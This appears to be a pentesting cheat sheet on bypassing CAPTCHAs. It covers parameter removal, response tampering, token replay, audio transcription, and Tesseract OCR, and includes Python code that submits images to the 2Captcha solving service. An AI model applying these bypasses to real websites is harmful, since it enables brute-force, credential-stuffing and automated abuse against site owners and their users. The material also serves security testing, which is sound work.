# 🤖 Captcha Bypass

## Overview

CAPTCHAs block automated access and brute-force attacks. Various techniques can bypass weak or misconfigured CAPTCHA implementations.

---

## Parameter-Based Bypasses

```
# Simply remove the CAPTCHA parameter
POST /login
captcha=abc123  →  delete this field entirely

# Send empty value
captcha=
captcha=null
captcha=0
captcha=false

# Reuse a previously valid CAPTCHA token
captcha=PREVIOUSLY_VALID_TOKEN

# Keep same value across multiple requests (if server doesn't invalidate)
```

---

## Response Manipulation

```
# Intercept captcha validation response
{"captcha": "invalid"}  →  {"captcha": "valid"}
{"error": "captcha_failed"}  →  {"error": null}
{"success": false}  →  {"success": true}
```

---

## Token Replay Attack

```
1. Solve CAPTCHA once → get valid token
2. Record the token value
3. Replay the same token in subsequent requests
# Vulnerable if server doesn't invalidate used tokens
```

---

## Audio CAPTCHA

Google reCAPTCHA has an audio option:

```
1. Click "Get an audio challenge"
2. Download the audio file
3. Transcribe manually or use speech-to-text API
4. Submit the transcription

# Tools: 
# ReBreakCaptcha (for reCAPTCHA v2 audio)
# Amazon Transcribe / Google Speech-to-Text API
```

---

## OCR-Based (Image CAPTCHA)

```python
# Tesseract OCR (basic image CAPTCHAs)
pip install pytesseract Pillow
import pytesseract
from PIL import Image

text = pytesseract.image_to_string(Image.open("captcha.png"))
print(text.strip())

# For complex CAPTCHAs: use 2captcha.com or anti-captcha.com API
```

---

## Third-Party Solving Services

```python
# 2Captcha API ($2–$3 per 1000 CAPTCHAs)
import requests

# Submit task
r = requests.post("https://2captcha.com/in.php", data={
    "key": "YOUR_API_KEY",
    "method": "base64",
    "body": BASE64_CAPTCHA_IMAGE,
    "json": 1
})
task_id = r.json()["request"]

# Poll for result
import time
time.sleep(10)
r = requests.get(f"https://2captcha.com/res.php?key=KEY&action=get&id={task_id}&json=1")
captcha_solution = r.json()["request"]
```

---

## reCAPTCHA v2 Token Bypass

reCAPTCHA v2 generates a `g-recaptcha-response` token. Some sites only validate it client-side:

```
# Check if server validates the token
1. Submit form with random/empty g-recaptcha-response
2. If request succeeds → server doesn't validate!

# Also test with expired token (submit after token expires)
```

---

## Captcha Image Analysis

```
# Low entropy CAPTCHAs (math-based)
# "What is 3 + 7?" → just parse and compute

# Predictable CAPTCHAs
# Same CAPTCHA for same session → enumerate session IDs  

# CAPTCHA returned in response
# Some apps return the answer in a hidden field or cookie
```

---

## Checklist

- [ ] Try removing the CAPTCHA parameter entirely
- [ ] Try sending empty/null CAPTCHA value
- [ ] Reuse a previously valid CAPTCHA token in new requests
- [ ] Check server-side validation by modifying the response
- [ ] Try the audio challenge manually or with speech-to-text
- [ ] Use OCR (tesseract) on simple image CAPTCHAs
- [ ] Check if `g-recaptcha-response` is validated server-side
- [ ] Check if CAPTCHA answer is stored in cookie/hidden field

---

## References

- [HackTricks - CAPTCHA Bypass](https://book.hacktricks.xyz/pentesting-web/captcha-bypass)
- [2Captcha API](https://2captcha.com/api-docs)
- [PayloadsAllTheThings - CAPTCHA Bypass](https://github.com/swisskyrepo/PayloadsAllTheThings)
